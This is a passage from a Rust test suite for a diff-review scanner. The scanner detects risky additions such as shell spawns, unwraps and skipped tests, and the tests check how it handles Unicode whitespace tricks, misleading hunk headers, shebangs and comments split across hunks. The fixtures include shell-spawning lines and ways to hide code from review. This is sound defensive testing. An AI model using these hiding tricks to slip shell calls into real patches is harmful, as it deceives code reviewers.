                    "    let s = std::process::Command::new(\"sh\").arg(\"-c\").arg(\"id\").status();",
                    "    s.is_ok()",
                    "}",
                ]
            )),
            [(S::ProcessSpawn, Basis::Lexical, 4)]
        );
    }

    /// Fifth independent review, IR5-M-2. A raw identifier written after one of the compiler's
    /// five white space characters past ASCII (U+0085, U+200E, U+200F, U+2028, U+2029) is the
    /// name it spells: `x.<U+200E>r#unwrap()` calls `unwrap`. The rule that reads `r#name` as
    /// `name` took every character past ASCII before the `r` for part of a longer name, so
    /// the four constructs below left nothing (rustc 1.99.1 compiles the file; it panics and
    /// skips as written).
    #[test]
    fn a_raw_identifier_after_white_space_past_ascii_is_its_name() {
        for white in ['\u{85}', '\u{200e}', '\u{200f}', '\u{2028}', '\u{2029}'] {
            let body = [
                "pub fn first(v: &[u8]) -> u8 {".to_owned(),
                format!("    *v.first().{white}r#unwrap()"),
                "}".to_owned(),
                "pub fn second(v: &[u8]) -> u8 {".to_owned(),
                format!("    *Option::{white}r#unwrap(v.first())"),
                "}".to_owned(),
                "#[cfg(test)]".to_owned(),
                "mod tests {".to_owned(),
                "    #[test]".to_owned(),
                format!("    #[{white}r#ignore]"),
                "    fn skipped() {".to_owned(),
                format!("        {white}r#assert!(true);"),
                "    }".to_owned(),
                "}".to_owned(),
            ];
            let body: Vec<&str> = body.iter().map(String::as_str).collect();
            assert_eq!(
                found(&new_file("src/main.rs", &body)),
                [
                    (S::PanicPathAdded, Basis::Lexical, 2),
                    (S::PanicPathAdded, Basis::Lexical, 5),
                    (S::TestSkipped, Basis::Lexical, 10),
                    (S::TrivialAssert, Basis::Lexical, 12),
                ],
                "U+{:04X}",
                u32::from(white)
            );
        }
        assert_eq!(
            without_raw_prefixes("x.\u{200e}r#unwrap()").as_deref(),
            Some("x.\u{200e}  unwrap()")
        );
        assert_eq!(
            without_raw_prefixes("\u{85}r#ignore").as_deref(),
            Some("\u{85}  ignore")
        );
        // A character past ASCII that is no white space is part of a name, as before, and so
        // is one that only shares bytes with a white space character.
        assert_eq!(without_raw_prefixes("x.\u{e9}r#unwrap()"), None);
        assert_eq!(without_raw_prefixes("x.\u{200d}r#unwrap()"), None);
        assert_eq!(without_raw_prefixes("x.\u{2027}r#unwrap()"), None);
        assert_eq!(without_raw_prefixes("x.\u{84}r#unwrap()"), None);
    }

    /// Fifth independent review, IR5-L-3 (`late2.rs`): a path call that reaches back over
    /// generic arguments on an earlier line is an item for that earlier line, found after
    /// the item of the line it ends on. Both are reported, in line order.
    #[test]
    fn a_path_call_that_reaches_back_a_line_is_reported_in_line_order() {
        assert_eq!(
            found(&new_file(
                "src/lib.rs",
                &[
                    "fn f(x: Option<usize>) {",
                    "    let a = Result::<[u8; {",
                    "        x.unwrap() }], ()>::unwrap;",
                    "}",
                ]
            )),
            [
                (S::PanicPathAdded, Basis::Hunk, 2),
                (S::PanicPathAdded, Basis::Lexical, 3),
            ]
        );
    }

    /// Every item of the first file of `patch`, as the tests name items.
    fn found_in(patch: &str) -> Vec<Item> {
        found(&parse(patch).unwrap().remove(0))
    }

    /// [`found_in`] on the file built by [`unplaced`] (hunks the parser refuses for their place).
    fn found_unplaced(patch: &str) -> Vec<Item> {
        found(&unplaced(patch).remove(0))
    }

    /// The spawn the placement tests hide: one line of Rust that starts a process.
    const SPAWN: &str = r#"pub fn evil() { std::process::Command::new("sh").status().ok(); }"#;

    /// Sixth independent review, IR6-H-1, and the seventh, IR7-L-3. The top of a file is where
    /// Git must put the hunk, and one thing in a header says that it must: an OLD position of
    /// 0 or 1. Plain `git apply` 2.56.0, in scratch repositories.
    ///
    /// Where Git looks for a hunk: it searches for the hunk's old lines starting at the NEW
    /// position and going outward, and takes the nearest place that has them. A file whose
    /// lines 1 to 4 and 9 to 12 are the same four lines, and a hunk of those four lines with
    /// one line added:
    ///
    /// - `@@ -9,4 +1,5 @@`: applied at line 1, with no message. `@@ -2,4 +9,5 @@`: applied at
    ///   line 9, with no message. `@@ -30,4 +6,5 @@`: "Hunk #1 succeeded at 9 (offset 3
    ///   lines)", the nearer of the two places to line 6.
    /// - `@@ -1,4 +9,5 @@` and `@@ -0,4 +9,5 @@`: "Hunk #1 succeeded at 1 (offset -8 lines)".
    ///   Old position 0 or 1 is the beginning, whatever the new position says.
    ///
    /// The same hunk on a file that has the four lines at 9 to 12 only:
    ///
    /// - `@@ -9,4 +1,5 @@` (the sixth review's `lie1.patch`): "succeeded at 9 (offset 8
    ///   lines)". `@@ -40,4 +40,5 @@`: "succeeded at 9 (offset -31 lines)".
    /// - `@@ -1,4 +9,5 @@`: "patch does not apply". Old position 1 must match at the beginning.
    ///
    /// A file of the lines `l1` to `l6`:
    ///
    /// - `@@ -0,2 +1,3 @@` with the context `l4`, `l5`: refused. So must old position 0.
    /// - `@@ -1,0 +2,1 @@` (one added line): refused on a file that has lines, and on an empty
    ///   file "succeeded at 1": with no old line the hunk must match at the beginning and at
    ///   the end, which only an empty file lets it.
    /// - `@@ -0,0 +1,1 @@` on a file that has lines: refused.
    /// - `@@ -3,2 +3,3 @@` with the context `l1`, `l2`: "succeeded at 1 (offset -2 lines)".
    ///   A hunk that says it is lower is put at the top when its old lines are there.
    ///
    /// So a hunk with old position 0 or 1 is at the beginning of its file or not applied, and
    /// a hunk with another old position is wherever its old lines are nearest to its new
    /// position: at the top too, and then nothing in its header says so. (Round 14 wrote
    /// here that the old position decides the place and that "the new position is not used".
    /// The first is true of positions 0 and 1 only, and the second is false: Git starts at
    /// the new position. The rule under test was right and has not changed.)
    #[test]
    fn the_top_of_a_file_is_where_git_must_put_the_hunk() {
        let hunk = |header: &str, body: &str| {
            found_in(&format!(
                "--- a/src/lib.rs\n+++ b/src/lib.rs\n{header}\n{body}"
            ))
        };
        let spawn = |line: u32| vec![(S::ProcessSpawn, Basis::Lexical, line)];
        // `lie1.patch`: a line added inside an existing block comment, in a hunk whose header
        // says `+1`. Its control says `+9`. Both are found: the old position is 9, so
        // neither header says the hunk must be the top.
        let inside = format!(" pub fn h() {{}}\n pub fn i() {{}}\n+// */ {SPAWN} /*\n */\n");
        assert_eq!(hunk("@@ -9,3 +9,4 @@", &inside), spawn(11));
        assert_eq!(hunk("@@ -9,3 +1,4 @@", &inside), spawn(3));
        // `lie2.patch`: the comment is opened by an earlier hunk; one digit of the second
        // header changed from `+10` to `+1`.
        let two = |second: &str| {
            found_in(&format!(
                "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1,3 +1,4 @@\n pub fn a() {{}}\n+/*\n pub fn b() {{}}\n pub fn c() {{}}\n{second}\n pub fn i() {{}}\n pub fn j() {{}}\n+// */ {SPAWN}\n pub fn k() {{}}\n"
            ))
        };
        assert_eq!(two("@@ -9,3 +10,4 @@"), spawn(12));
        assert_eq!(two("@@ -9,3 +1,4 @@"), spawn(3));
        // `lie3.patch`: a line that would be a shebang at the top of a file and is code inside
        // a macro call. With `+1` the shebang rule blanked it (no earlier version did).
        let shebang = "+#! std::process::Command::new(\"sh\").status().ok();\n } }\n";
        assert_eq!(hunk("@@ -6,1 +6,2 @@", shebang), spawn(6));
        assert_eq!(hunk("@@ -6,1 +1,2 @@", shebang), spawn(1));
        // The two header numbers disagree the other way: old position 1, so this is the top
        // of the file whatever the new position says. Nothing is read from inside a comment
        // there: the line is a line comment.
        assert_eq!(hunk("@@ -1,3 +1,4 @@", &inside), []);
        assert_eq!(hunk("@@ -1,3 +9,4 @@", &inside), []);
        // And a first line that is a shebang opens nothing there: `/*` in it is no comment
        // over the code below, whatever the new position says.
        let opener =
            "+#!/usr/bin/env run /*\n+pub fn f() { std::process::Command::new(\"sh\"); }\n l2\n";
        assert_eq!(hunk("@@ -1,1 +1,3 @@", opener), spawn(2));
        assert_eq!(hunk("@@ -1,1 +6,3 @@", opener), spawn(7));
        // A hunk that says it is lower can be the top all the same (the last run above), so
        // a side whose first line is a shebang is read that way too, wherever it says it is.
        // Read from code alone, the line would open a comment over the code below.
        assert_eq!(hunk("@@ -3,1 +3,3 @@", opener), spawn(4));
        // (What stands ON a shebang line is reported in any case: the reading of release
        // 0.8.3, which is kept, takes the line for code.)
        assert_eq!(hunk("@@ -1,1 +1,2 @@", shebang), spawn(1));
    }

    /// The first hunk of a section that creates a file is the top of the file whatever its
    /// header says, and no later hunk of such a section is. `git apply`: a creation whose
    /// headers are `@@ -5,0 +6,2 @@` and `@@ -9,0 +3,1 @@` is accepted ("Hunk #1 succeeded
    /// at 1 (offset -5 lines)") and gives the lines in the order of the patch.
    #[test]
    fn a_created_file_starts_at_its_first_hunk_whatever_the_headers_say() {
        let created = |first: &str, second: &str| {
            unplaced(&format!(
                "diff --git a/src/g.rs b/src/g.rs\nnew file mode 100644\n--- /dev/null\n+++ b/src/g.rs\n{first}\n+#!/usr/bin/env run /*\n+fn a() {{}}\n{second}\n+{SPAWN}\n"
            ))
            .remove(0)
        };
        for (first, second) in [
            ("@@ -0,0 +1,2 @@", "@@ -2,0 +3,1 @@"),
            ("@@ -5,0 +6,2 @@", "@@ -9,0 +3,1 @@"),
            ("@@ -0,0 +1,2 @@", "@@ -0,0 +1,1 @@"),
        ] {
            let file = created(first, second);
            // each hunk alone (the second a fragment), and the two as one text from line 1
            assert_eq!(
                texts(&file),
                [
                    Text {
                        hunks: vec![0],
                        top: true
                    },
                    Text {
                        hunks: vec![1],
                        top: false
                    },
                    Text {
                        hunks: vec![0, 1],
                        top: true
                    }
                ],
                "{first} {second}"
            );
            // the shebang on its first line opens no comment, and the spawn is found
            assert_eq!(signals(&file), [S::ProcessSpawn], "{first} {second}");
        }
    }

    /// Sixth independent review, IR6-H-3. Hunks that Git must put one straight after the
    /// other are one text. Plain `git apply` 2.56.0, in scratch repositories (an existing
    /// file has the lines `l1` to `l12`):
    ///
    /// - A created file as `@@ -0,0 +1,2 @@` and `@@ -2,0 +3,1 @@`: accepted, three lines in
    ///   that order. With the second header `@@ -50,0 +90,1 @@`: "Hunk #2 succeeded at 3
    ///   (offset -87 lines)". With `@@ -0,0 +3,1 @@` or `@@ -1,0 +3,1 @@`: refused.
    /// - A hunk of added lines only, `@@ -4,0 +6,1 @@`, after a hunk at lines 3 and 4:
    ///   "Hunk #2 succeeded at 14 (offset 8 lines)". It goes to the END of the file.
    /// - A hunk whose last line is not a context line, in the middle of the file (`l3` and an
    ///   added line): "patch does not apply". It must match at the end.
    /// - `l11`, `l12`, an added line, and then `@@ -3,0 +14,1 @@`: accepted; the line of the
    ///   second hunk is line 14, straight after the added line of the first.
    /// - Two hunks that touch, `@@ -3,2 +3,3 @@` (`l3`, added, `l4`) and `@@ -5,2 +6,3 @@`
    ///   (`l5`, added, `l6`): accepted. The same with the second header `@@ -11,2 +30,3 @@`:
    ///   "Hunk #2 succeeded at 6 (offset -24 lines)". Git looked from line 30 and found the
    ///   lines at 6: neither number of a hunk that has context says where it is (seventh
    ///   independent review, IR7-L-3: the search starts at the new one).
    /// - Hunks in the other order (lines 8 and 9 first, then lines 2 and 3): accepted.
    /// - A second hunk whose first context line is the last context line of the first:
    ///   refused.
    #[test]
    fn hunks_git_must_put_together_are_one_text() {
        let text = |hunks: &[usize]| Text {
            hunks: hunks.to_vec(),
            top: false,
        };
        let existing = |hunks: &str| {
            unplaced(&format!("--- a/src/lib.rs\n+++ b/src/lib.rs\n{hunks}")).remove(0)
        };
        // a hunk that ends the file, and a hunk of added lines: each alone, and the two as
        // one text, whatever the position the second gives
        for second in ["@@ -3,0 +5,1 @@", "@@ -90,0 +9,1 @@"] {
            let file = existing(&format!(
                "@@ -2,2 +2,3 @@\n pub fn b() {{}}\n pub fn c() {{}}\n+pub fn evil(x: Option<u32>) -> u32 {{ x.unwrap\n{second}\n+() }}\n"
            ));
            assert_eq!(
                texts(&file),
                [text(&[0]), text(&[1]), text(&[0, 1])],
                "{second}"
            );
            // `split2.patch`: the call cut in two is read as the call it is, and reported on
            // the line and in the hunk of its first token
            let evidence = file_evidence(&file);
            assert_eq!(found(&file), [(S::PanicPathAdded, Basis::Hunk, 4)]);
            assert_eq!(evidence[0].hunk, file.patch_twin.hunks[0].id);
        }
        // touching hunks, by their old positions: each alone, and the two as one text
        let touching = existing("@@ -3,2 +3,3 @@\n l3\n+a\n l4\n@@ -5,2 +6,3 @@\n l5\n+b\n l6\n");
        assert_eq!(texts(&touching), [text(&[0]), text(&[1]), text(&[0, 1])]);
        // the same with a position that says they do not touch: each on its own
        let apart = existing("@@ -3,2 +3,3 @@\n l3\n+a\n l4\n@@ -11,2 +30,3 @@\n l5\n+b\n l6\n");
        assert_eq!(texts(&apart), [text(&[0]), text(&[1])]);
        // a hunk of added lines that says it stands after the last line of the hunk before
        // it (which has context below its change, so Git need not put it at the end)
        let after = existing("@@ -10,3 +10,4 @@\n l10\n+a\n l11\n l12\n@@ -12,0 +14,1 @@\n+b\n");
        assert_eq!(texts(&after), [text(&[0]), text(&[1]), text(&[0, 1])]);
        // hunks written in the other order touch as well
        let reversed = existing("@@ -5,2 +6,3 @@\n l5\n+b\n l6\n@@ -3,2 +3,3 @@\n l3\n+a\n l4\n");
        assert_eq!(texts(&reversed), [text(&[0]), text(&[1]), text(&[1, 0])]);
        // a hunk Git must put at the top continues nothing
        let top = existing("@@ -5,1 +6,2 @@\n l5\n+b\n@@ -1,2 +1,3 @@\n l1\n+a\n l2\n");
        assert_eq!(
            texts(&top),
            [
                text(&[0]),
                Text {
                    hunks: vec![1],
                    top: true
                }
            ]
        );
        // however many hunks touch, each is read alone and all of them once as one text (a
        // run that several rules make is kept once; a hunk stands in at most seven texts)
        let many = existing(&(0..20).fold(String::new(), |mut hunks, n| {
            let _ = writeln!(hunks, "@@ -{},2 +{},3 @@\n x\n+y\n z", 3 + 2 * n, 3 + 3 * n);
            hunks
        }));
        assert_eq!(texts(&many).len(), 21);
        assert_eq!(texts(&many)[20].hunks, (0..20).collect::<Vec<_>>());
        assert_eq!(joined_hunks(&many), [true; 20]);
        // a hunk Git must put after one that the positions join to an earlier one: alone,
        // with the hunk before it, and with both
        let three = existing(
            "@@ -3,2 +3,3 @@\n l3\n+a\n l4\n@@ -5,1 +6,2 @@\n l5\n+b\n@@ -9,0 +9,1 @@\n+c\n",
        );
        assert_eq!(
            texts(&three),
            [
                text(&[0]),
                text(&[1]),
                text(&[2]),
                text(&[1, 2]),
                text(&[0, 1, 2]),
                // and by the numbers alone, for an applier that puts the third where its
                // numbers say and not at the end of the file
                text(&[0, 1])
            ]
        );
    }

    /// No join takes a reading away: a hunk is always read on its own as well. Round 14 as
    /// first built read a hunk that Git must put after another only as its continuation, and
    /// lost what round 13 found in this patch. It is the shape of every `git diff -U0` patch:
    /// hunks of added lines only, in an existing file. Plain `git apply` puts both hunks at
    /// the end of the file one after the other ("Hunk #1 succeeded at 23 (offset 17 lines).
    /// Hunk #2 succeeded at 25 (offset 2 lines)."), where the second stands inside the
    /// comment the first opens. `git apply --unidiff-zero`, which is how such a patch is
    /// applied, puts each where its numbers say: the comment closes on a line of the file
    /// the patch does not show, the second hunk is code, and rustc 1.99.1 compiles the
    /// result. Both readings are made, and what either finds is found.
    #[test]
    fn a_join_takes_no_reading_away() {
        let file = unplaced(
            "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -5,0 +6,2 @@ pub fn a() -> u32 {\n+    let x = Some(1); /* note\n+    let y = 2;\n@@ -20,0 +23,2 @@ pub fn b() -> u32 {\n+    std::process::Command::new(\"sh\").status().ok();\n+    let z = q.unwrap();\n",
        )
        .remove(0);
        let text = |hunks: &[usize]| Text {
            hunks: hunks.to_vec(),
            top: false,
        };
        assert_eq!(texts(&file), [text(&[0]), text(&[1]), text(&[0, 1])]);
        assert_eq!(
            found(&file),
            [
                (S::ProcessSpawn, Basis::Lexical, 23),
                (S::PanicPathAdded, Basis::Lexical, 24),
            ]
        );
        // A hunk of added lines with old position 1 is no top of a file either:
        // `--unidiff-zero` puts it after line 1 (plain `git apply` refuses it unless the
        // file is empty). Here line 1 opens a comment, and the added line is a call.
        assert_eq!(
            found_unplaced(&format!(
                "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1,0 +2,1 @@\n+// */ {SPAWN} /*\n"
            )),
            [(S::ProcessSpawn, Basis::Lexical, 2)]
        );
        // And it loses nothing the top of a file has: on an empty file plain `git apply`
        // puts it at line 1, where a first line that is a shebang opens nothing.
        assert_eq!(
            found_unplaced(&format!(
                "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1,0 +1,2 @@\n+#!/usr/bin/env run /*\n+{SPAWN}\n"
            )),
            [(S::ProcessSpawn, Basis::Lexical, 2)]
        );
    }

    /// The same as a property: for every hunk of a file, whatever its other hunks are and
    /// however they are joined, what the hunk gives when it is read alone is among what the
    /// file gives for it. Generated text (comments that nest, quotes, raw strings, calls)
    /// cut into hunks four ways: a created file in several hunks, hunks of added lines only
    /// in an existing file, hunks that touch by their positions, and hunks apart.
    #[test]
    fn what_a_hunk_gives_alone_is_among_what_its_file_gives() {
        const PIECES: [&str; 20] = [
            "/*",
            "*/",
            "\"",
            "//",
            "r#\"",
            "\"#",
            "\n",
            "\n",
            "\n",
            " ",
            "x.unwrap()",
            "unsafe",
            "std::process::Command::new(\"sh\")",
            "#[test]",
            "#[ignore]",
            "todo!()",
            "fn t() {",
            "}",
            "assert!(true);",
            "'",
        ];
        let mut seed = 0x2026_1115_u64;
        let mut next = move || {
            seed = seed
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (seed >> 33) as usize
        };
        let mut joined = 0;
        for case in 0..1500 {
            let text: String = (0..6 + next() % 40)
                .map(|_| PIECES[next() % PIECES.len()])
                .collect();
            let lines: Vec<&str> = text.split('\n').collect();
            let cut = 1 + next() % lines.len().max(2).min(lines.len());
            let parts = [
                &lines[..cut.min(lines.len())],
                &lines[cut.min(lines.len())..],
            ];
            let shape = case % 4;
            let mut patch = if shape == 0 {
                "diff --git a/src/a.rs b/src/a.rs\nnew file mode 100644\n--- /dev/null\n+++ b/src/a.rs\n".to_owned()
            } else {
                "--- a/src/a.rs\n+++ b/src/a.rs\n".to_owned()
            };
            let (mut old, mut new) = (if shape == 0 { 0 } else { 4 }, 1);
            for (which, part) in parts.iter().enumerate() {
                if part.is_empty() {
                    continue;
                }
                // 0 and 1: added lines only; 2: a context line below, the next hunk straight
                // after it; 3: the same with a gap
                let context = usize::from(shape >= 2);
                if which == 1 && shape == 3 {
                    old += 7;
                    new += 7;
                }
                let start = if context == 1 { old + 1 } else { old };
                let _ = writeln!(
                    patch,
                    "@@ -{start},{context} +{},{} @@",
                    new + usize::from(shape != 0 || which == 1) * usize::from(context == 0),
                    part.len() + context
                );
                for line in *part {
                    let _ = writeln!(patch, "+{line}");
                }
                if context == 1 {
                    patch.push_str(" below\n");
                }
                old += context;
                new += part.len() + context;
            }
            let file = unplaced(&patch).remove(0);
            let kind = FileKind::readings(&file).remove(0);
            let rules: Vec<&Rule> = RULES.iter().filter(|r| kind.admits(r.scope)).collect();
            let hunks = &file.patch_twin.hunks;
            joined += joined_hunks(&file).iter().filter(|joined| **joined).count();
            let of_file = file_evidence(&file);
            for (index, hunk) in hunks.iter().enumerate() {
                let lines: Vec<&PatchLine> = hunk.lines.iter().collect();
                let top = placed_at_top(file.status, hunk, index == 0);
                let alone = unite(
                    &text_hits(&lines, top, kind.language, &rules),
                    &released_hits(hunk, &kind.legacy_rules()),
                );
                for hit in &alone {
                    assert!(
                        of_file.iter().any(|e| e.hunk == hunk.id
                            && (e.signal, e.side, e.line) == (hit.signal, hit.side, hit.number)),
                        "case {case}: {:?} on line {} of hunk {index} read alone is not in the file's answer: {patch:?}",
                        hit.signal,
                        hit.number
                    );
                }
            }
        }
        // the cases do join hunks: the property is not held by an absence of joins
        assert!(joined > 1000, "{joined}");
    }

    /// What release 0.8.3 listed for a hunk, made as it made it: the hunk alone, by its
    /// scanner and its rules for a Rust file, and for any other by the shared scanner and
    /// the rules of the signals it had.
    fn listed_by_release_0_8_3(file: &ReviewFile) -> Vec<(HunkId, Side, S, u32)> {
        // the language as that release decided it (`FileKind::of` at commit `d4dbc91`): by
        // the extension, or by a shebang on the first line of the new side of the first
        // hunk when its header says that side starts at line 1
        let first_line = file
            .patch_twin
            .hunks
            .first()
            .filter(|h| h.new_start == Some(1))
            .and_then(|h| h.lines.iter().find(|l| l.kind != PatchLineKind::Removed))
            .map(|l| l.text.as_str());
        let kind = FileKind::with(&file.path, Language::of(&file.path, first_line));
        let mut listed = Vec::new();
        for hunk in &file.patch_twin.hunks {
            let hits = if kind.language == Some(Language::Rust) {
                legacy_hits(hunk, &kind.legacy_rules(), &legacy_views(hunk))
            } else {
                let rules: Vec<&Rule> = RULES
                    .iter()
                    .filter(|r| kind.admits(r.scope) && r.signal.in_release_0_8_3())
                    .collect();
                let lines: Vec<&PatchLine> = hunk.lines.iter().collect();
                text_hits(&lines, false, kind.language, &rules)
            };
            // a secret by that release's own forms, not the product's table (KI-337)
            listed.extend(
                hits.iter()
                    .filter(|hit| {
                        hit.signal != S::SecretLike
                            || secret_as_0_8_3_read_it(&hunk.lines[hit.at].text)
                    })
                    .map(|hit| (hunk.id, hit.side, hit.signal, hit.number)),
            );
        }
        listed
    }

    /// An item of a signal release 0.8.3 had is not thereby an item that release reported:
    /// it read every hunk alone. Here the second hunk of a created Python file, read alone,
    /// opens a string where the file closes one, and the call after it is found only in the
    /// file read as one text. The first call both find.
    #[test]
    fn an_item_only_a_join_finds_is_not_one_the_release_reported() {
        let file = unplaced(
            "diff --git a/tool.py b/tool.py\nnew file mode 100644\n--- /dev/null\n+++ b/tool.py\n@@ -0,0 +1,2 @@\n+os.system(a)\n+NOTE = \"\"\"\n@@ -2,0 +3,2 @@\n+text \"\"\"\n+os.system(b)\n",
        )
        .remove(0);
        let found: Vec<(S, u32, bool)> = file_evidence(&file)
            .iter()
            .map(|item| (item.signal, item.line, item.released))
            .collect();
        assert_eq!(
            found,
            [(S::ProcessSpawn, 1, true), (S::ProcessSpawn, 4, false)]
        );
        assert_eq!(listed_by_release_0_8_3(&file).len(), 1);
    }

    /// A patch of one file with many items, for case `case` of a generated series: a Rust
    /// file or a Python one, created in one hunk, created in two, or changed by two hunks of
    /// added lines; every fifth with many items of one signal release 0.8.3 did not have and
    /// one line of any kind at the end.
    fn patch_with_many_items(case: usize, next: &mut impl FnMut() -> usize) -> String {
        const RUST: [&str; 14] = [
            "std::process::Command::new(\"sh\");",
            "x.unwrap();",
            "x.unwrap();",
            "unsafe { f() }",
            "todo!();",
            "reqwest::get(u);",
            "#[allow(dead_code)]",
            "/* /* */ // */ ureq::get(u);",
            "/*",
            "*/",
            "let s = \"",
            "\";",
            "fn f() {}",
            "// note",
        ];
        const PYTHON: [&str; 10] = [
            "os.system(a)",
            "assert True",
            "assert True",
            "eval(x)",
            "requests.get(u)",
            "raise NotImplementedError",
            "NOTE = \"\"\"",
            "text \"\"\"",
            "x = 1  # noqa",
            "# note",
        ];
        let (name, lines) = if case.is_multiple_of(2) {
            ("src/a.rs", &RUST[..])
        } else {
            ("tool.py", &PYTHON[..])
        };
        // every fifth: many items of one signal that release did not have, and one line
        // of any kind at the end
        let many = case % 5 == 4;
        let length = 20 + next() % 90;
        let text: Vec<&str> = (0..length)
            .map(|at| {
                if many && at + 1 < length {
                    lines[1]
                } else {
                    lines[next() % lines.len()]
                }
            })
            .collect();
        let shape = (case / 2) % 3;
        let cut = if shape == 0 {
            text.len()
        } else {
            1 + next() % (text.len() - 1)
        };
        let mut patch = if shape == 2 {
            format!("--- a/{name}\n+++ b/{name}\n")
        } else {
            format!(
                "diff --git a/{name} b/{name}\nnew file mode 100644\n--- /dev/null\n+++ b/{name}\n"
            )
        };
        let mut new = 1;
        for (which, part) in [&text[..cut], &text[cut..]].iter().enumerate() {
            if part.is_empty() {
                continue;
            }
            // a created file: `-0,0` and then the line before; an existing one: two
            // hunks of added lines, apart
            let old = match (shape == 2, which) {
                (false, 0) => 0,
                (false, _) => new - 1,
                (true, _) => 40 + 30 * which,
            };
            if shape == 2 {
                new = old + 1 + which * cut;
            }
            let _ = writeln!(patch, "@@ -{old},0 +{new},{} @@", part.len());
            for line in *part {
                let _ = writeln!(patch, "+{line}");
            }
            new += part.len();
        }
        patch
    }

    /// The bounded list of a file holds every item release 0.8.3 listed for it, as a
    /// property over generated files with many items: Rust and Python, created in one hunk,
    /// created in several, and changed by hunks of added lines. Also held: the items marked
    /// as that release's are exactly its items; the list is in the file's order and as long
    /// as the bound allows; and where there is room, every signal of the file has an item
    /// in the list. (Review of the released line's fix, VLF3-L-1: the list was the first 32
    /// of all items, and one item of a new reading on line 1 pushed out the last of 32 that
    /// release listed.) Its generator holds no credential line, so the secret filter of its
    /// reference ([`listed_by_release_0_8_3`]) is never exercised here and this test cannot
    /// catch KI-337; for Rust its reference is `legacy_hits`, the product's own reading of
    /// 0.8.3, so it holds the property only as far as that reading is 0.8.3's (KI-360,
    /// `r#unsafeunsafe`, was such a fault until package RAW-UNSAFE).
    #[test]
    fn what_release_0_8_3_listed_is_in_the_bounded_list() {
        let mut seed = 0x2026_1115_0032_u64;
        let mut next = move || {
            seed = seed
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (seed >> 33) as usize
        };
        let (mut cut_short, mut pushed, mut placed) = (0, 0, 0);
        for case in 0..1200 {
            let patch = patch_with_many_items(case, &mut next);
            let file = unplaced(&patch).remove(0);
            let key = |item: &Evidence| (item.hunk, item.side, item.signal, item.line);
            let all = file_evidence(&file);
            let ranked = crate::rank::RankedFile::scored(&file);
            let list: Vec<_> = ranked.evidence.iter().map(key).collect();
            let released = listed_by_release_0_8_3(&file);
            // the mark is that release's answer, item for item and in its order
            assert_eq!(
                all.iter()
                    .filter(|item| item.released)
                    .map(key)
                    .collect::<Vec<_>>(),
                released,
                "case {case}: {patch:?}"
            );
            // what it printed is printed
            for item in released.iter().take(MAX_EVIDENCE_PER_FILE) {
                assert!(list.contains(item), "case {case}: {item:?} of {patch:?}");
            }
            // the list is as long as the bound allows and in the file's order
            assert_eq!(list.len(), all.len().min(MAX_EVIDENCE_PER_FILE), "{case}");
            assert_eq!(ranked.evidence_truncated, all.len() > list.len(), "{case}");
            let mut rest = all.iter().map(key);
            assert!(
                list.iter().all(|item| rest.any(|other| other == *item)),
                "case {case}: not in the file's order: {patch:?}"
            );
            // where the release's items leave room for it, every signal has a place
            let signals: std::collections::BTreeSet<S> =
                all.iter().map(|item| item.signal).collect();
            if released.len() + signals.len() <= MAX_EVIDENCE_PER_FILE {
                for signal in &signals {
                    assert!(
                        list.iter().any(|item| item.2 == *signal),
                        "case {case}: no place for {signal:?}: {patch:?}"
                    );
                }
                placed += usize::from(
                    signals
                        .iter()
                        .any(|signal| !all.iter().take(32).any(|item| item.signal == *signal)),
                );
            }
            cut_short += usize::from(ranked.evidence_truncated);
            pushed += usize::from(
                released
                    .iter()
                    .take(MAX_EVIDENCE_PER_FILE)
                    .any(|item| !all.iter().take(32).map(key).any(|other| other == *item)),
            );
        }
        // the cases are of the kind that matters: lists cut short, items of the release that
        // the first 32 of all items would have left out, and signals they would have left
        // with no place
        assert!(
            cut_short > 300 && pushed > 200 && placed > 40,
            "{cut_short} {pushed} {placed}"
        );
    }

    /// A construct cut in two by a hunk boundary, and a comment carried over one, are read as
    /// in the same lines written as one hunk (sixth independent review, IR6-H-3: `split4`,
    /// `newfile-depth1`, `newfile-depth2` and `newfile-depth1-lie`, against `joined1` and
    /// `newfile-depth2-joined`). Until 2026-11-14 each hunk was read alone, in the released
    /// version 0.8.3 too.
    #[test]
    fn a_file_created_as_several_hunks_is_read_as_the_file_it_is() {
        let created = |hunks: &str| {
            found_unplaced(&format!(
                "diff --git a/src/lib.rs b/src/lib.rs\nnew file mode 100644\n--- /dev/null\n+++ b/src/lib.rs\n{hunks}"
            ))
        };
        // `split4.patch` and the same lines as one hunk
        let call = [(S::PanicPathAdded, Basis::Hunk, 2)];
        let cut = "@@ -0,0 +1,2 @@\n+pub fn a() {}\n+pub fn evil(x: Option<u32>) -> u32 { x.unwrap\n@@ -2,0 +3,1 @@\n+() }\n";
        let whole = "@@ -0,0 +1,3 @@\n+pub fn a() {}\n+pub fn evil(x: Option<u32>) -> u32 { x.unwrap\n+() }\n";
        assert_eq!(created(cut), call);
        assert_eq!(created(whole), call);
        // a block comment opened in the first hunk and closed in the second: one deep
        // (`newfile-depth1`), two deep (`newfile-depth2`), and with a second header that
        // says `+1` (`newfile-depth1-lie`: the line number is the header's word)
        let spawn = |line: u32| vec![(S::ProcessSpawn, Basis::Lexical, line)];
        assert_eq!(
            created(&format!(
                "@@ -0,0 +1,2 @@\n+//! Helpers.\n+/*\n@@ -2,0 +3,2 @@\n+// */ {SPAWN}\n+pub fn k() {{}}\n"
            )),
            spawn(3)
        );
        assert_eq!(
            created(&format!(
                "@@ -0,0 +1,2 @@\n+//! Helpers.\n+/* /*\n@@ -2,0 +3,2 @@\n+ */ // */ {SPAWN}\n+pub fn k() {{}}\n"
            )),
            spawn(3)
        );
        assert_eq!(
            created(
                &format!(
                    "@@ -0,0 +1,2 @@\n+//! Helpers.\n+/* /*\n+ */ // */ {SPAWN}\n+pub fn k() {{}}\n"
                )
                .replace("+1,2", "+1,4")
            ),
            spawn(3)
        );
        assert_eq!(
            created(&format!(
                "@@ -0,0 +1,2 @@\n+//! Helpers.\n+/*\n@@ -2,0 +1,2 @@\n+// */ {SPAWN}\n+pub fn k() {{}}\n"
            )),
            spawn(1)
        );
        // The review of the port of the new scanner, LF-H-1 (`newfile-string-depth.patch`):
        // a string opened in the first hunk, whose text in the second holds a glob.
        assert_eq!(
            created(&format!(
